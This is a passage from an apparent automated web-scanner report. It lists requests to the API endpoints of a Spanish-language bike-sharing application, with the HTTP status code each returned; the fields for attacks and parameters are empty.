* URL: http://frontend/api/reportes/comercial%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/comercial (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/comercial%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/comercial (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/comercial/
  * Node Name: `http://frontend/api/reportes/comercial/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/flota%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/flota (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/flota%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/flota (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/flota/
  * Node Name: `http://frontend/api/reportes/flota/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/operacion%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/operacion (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/operacion%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/operacion (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/operacion/
  * Node Name: `http://frontend/api/reportes/operacion/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/resumen
  * Node Name: `http://frontend/api/reportes/resumen`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/resumen/
  * Node Name: `http://frontend/api/reportes/resumen/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/soporte%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/soporte (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/soporte%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/soporte (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/soporte/
  * Node Name: `http://frontend/api/reportes/soporte/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/reportes/usuarios%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=http%253A%252F%252Fwww.google.com%252F&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/usuarios (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/reportes/usuarios%3Fdesde=desde&hasta=hasta&agrupar=agrupar&comparar=false&incluirPrueba=false
  * Node Name: `http://frontend/api/reportes/usuarios (agrupar,comparar,desde,hasta,incluirPrueba)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/reportes/usuarios/
  * Node Name: `http://frontend/api/reportes/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte
  * Node Name: `http://frontend/api/soporte`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/
  * Node Name: `http://frontend/api/soporte/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/3616199833166756011
  * Node Name: `http://frontend/api/soporte/3616199833166756011`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets
  * Node Name: `http://frontend/api/soporte/tickets`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/
  * Node Name: `http://frontend/api/soporte/tickets/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10
  * Node Name: `http://frontend/api/soporte/tickets/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/1637901043199530773
  * Node Name: `http://frontend/api/soporte/tickets/10/1637901043199530773`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/10/586710497068621470
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/10/586710497068621470`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/anclajes/3442879356461914120
  * Node Name: `http://frontend/api/soporte/tickets/10/anclajes/3442879356461914120`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/10/5178396544599816368
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/10/5178396544599816368`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/pagos/8497134078161576662
  * Node Name: `http://frontend/api/soporte/tickets/10/pagos/8497134078161576662`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/10/6881898236516428229
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/10/6881898236516428229`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/strikes/6124501675587587856
  * Node Name: `http://frontend/api/soporte/tickets/10/strikes/6124501675587587856`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/usuario
  * Node Name: `http://frontend/api/soporte/tickets/10/usuario`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/usuario/
  * Node Name: `http://frontend/api/soporte/tickets/10/usuario/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/10/5684886471261140701
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/10/5684886471261140701`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/10/viajes/7564676192673218751
  * Node Name: `http://frontend/api/soporte/tickets/10/viajes/7564676192673218751`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/soporte/tickets/6605958797358755952
  * Node Name: `http://frontend/api/soporte/tickets/6605958797358755952`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/
  * Node Name: `http://frontend/api/strikes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/8907559457135802197
  * Node Name: `http://frontend/api/strikes/8907559457135802197`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario
  * Node Name: `http://frontend/api/strikes/usuario`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/
  * Node Name: `http://frontend/api/strikes/usuario/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/10
  * Node Name: `http://frontend/api/strikes/usuario/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/10/
  * Node Name: `http://frontend/api/strikes/usuario/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/strikes/usuario/6289356150583969981
  * Node Name: `http://frontend/api/strikes/usuario/6289356150583969981`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/
  * Node Name: `http://frontend/api/suscripciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/571825978781833190
  * Node Name: `http://frontend/api/suscripciones/571825978781833190`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/tickets%3F=
  * Node Name: `http://frontend/api/tickets`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets%3Fcategoria=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/tickets (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets/
  * Node Name: `http://frontend/api/tickets/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10
  * Node Name: `http://frontend/api/tickets/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/
  * Node Name: `http://frontend/api/tickets/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/2778573246511946919
  * Node Name: `http://frontend/api/tickets/10/2778573246511946919`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/5794566703445162421
  * Node Name: `http://frontend/api/tickets/5794566703445162421`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/abiertos%3Fcategoria=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/tickets/abiertos (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets/abiertos%3Fcategoria=ANCLAJE
  * Node Name: `http://frontend/api/tickets/abiertos (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/abiertos/
  * Node Name: `http://frontend/api/tickets/abiertos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/asignados%3Fcategoria=http%253A%252F%252Fwww.google.com%252F
  * Node Name: `http://frontend/api/tickets/asignados (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/tickets/asignados%3Fcategoria=ANCLAJE
  * Node Name: `http://frontend/api/tickets/asignados (categoria)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/asignados/
  * Node Name: `http://frontend/api/tickets/asignados/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/
  * Node Name: `http://frontend/api/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10
  * Node Name: `http://frontend/api/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/
  * Node Name: `http://frontend/api/usuarios/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/5847617709046577336
  * Node Name: `http://frontend/api/usuarios/10/5847617709046577336`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo
  * Node Name: `http://frontend/api/usuarios/10/bloqueo`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo/
  * Node Name: `http://frontend/api/usuarios/10/bloqueo/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/bloqueo/3488979643077341551
  * Node Name: `http://frontend/api/usuarios/10/bloqueo/3488979643077341551`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/3459920683569179727
  * Node Name: `http://frontend/api/usuarios/3459920683569179727`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/viajes/
  * Node Name: `http://frontend/api/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/4127909712409469006
  * Node Name: `http://frontend/api/viajes/4127909712409469006`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/actual
  * Node Name: `http://frontend/api/viajes/actual`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/actual/
  * Node Name: `http://frontend/api/viajes/actual/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/viajes/estadisticas/
  * Node Name: `http://frontend/api/viajes/estadisticas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/fuera-servicio
  * Node Name: `http://frontend/api/anclajes/10/fuera-servicio`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/fuera-servicio/
  * Node Name: `http://frontend/api/anclajes/10/fuera-servicio/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/habilitar
  * Node Name: `http://frontend/api/anclajes/10/habilitar`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/anclajes/10/habilitar/
  * Node Name: `http://frontend/api/anclajes/10/habilitar/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/estado
  * Node Name: `http://frontend/api/bicicletas/10/estado ()({estado})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/estado
  * Node Name: `http://frontend/api/bicicletas/10/estado ()({estado})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/estado/
  * Node Name: `http://frontend/api/bicicletas/10/estado/ ()({estado})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/leida
  * Node Name: `http://frontend/api/notificaciones/10/leida`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/notificaciones/10/leida/
  * Node Name: `http://frontend/api/notificaciones/10/leida/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/resolver
  * Node Name: `http://frontend/api/tickets/10/resolver`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/resolver/
  * Node Name: `http://frontend/api/tickets/10/resolver/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/tomar
  * Node Name: `http://frontend/api/tickets/10/tomar`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/tickets/10/tomar/
  * Node Name: `http://frontend/api/tickets/10/tomar/`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/prueba
  * Node Name: `http://frontend/api/usuarios/10/prueba ()({esPrueba})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/prueba/
  * Node Name: `http://frontend/api/usuarios/10/prueba/ ()({esPrueba})`
  * Method: `PATCH`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/fuera-de-servicio/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/habilitar
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/habilitar ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/habilitar
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/habilitar ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/habilitar/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/habilitar/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/confirmar
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/confirmar ()({referencia,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/confirmar
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/confirmar ()({referencia,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/confirmar/
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/confirmar/ ()({referencia,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/anular
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/anular
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/anular ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/anular/
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/anular/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/desbloquear
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/desbloquear
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/desbloquear ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/desbloquear/
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/desbloquear/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/cerrar
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/cerrar ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/cerrar
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/cerrar ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/cerrar/
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/cerrar/ ()({anclajeDestinoId,almacenId,estadoBicicleta,fechaFin,condonarExceso,motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones
  * Node Name: `http://frontend/api/admin/cupones ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones
  * Node Name: `http://frontend/api/admin/cupones ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/
  * Node Name: `http://frontend/api/admin/cupones/ ()({codigo,descripcion,tipo,valor,membresiaId,vigenteDesde,vigenteHasta,usosMaximos})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/activar
  * Node Name: `http://frontend/api/admin/cupones/10/activar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/activar/
  * Node Name: `http://frontend/api/admin/cupones/10/activar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/desactivar
  * Node Name: `http://frontend/api/admin/cupones/10/desactivar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/desactivar/
  * Node Name: `http://frontend/api/admin/cupones/10/desactivar/`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/liberar
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/liberar`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/liberar/
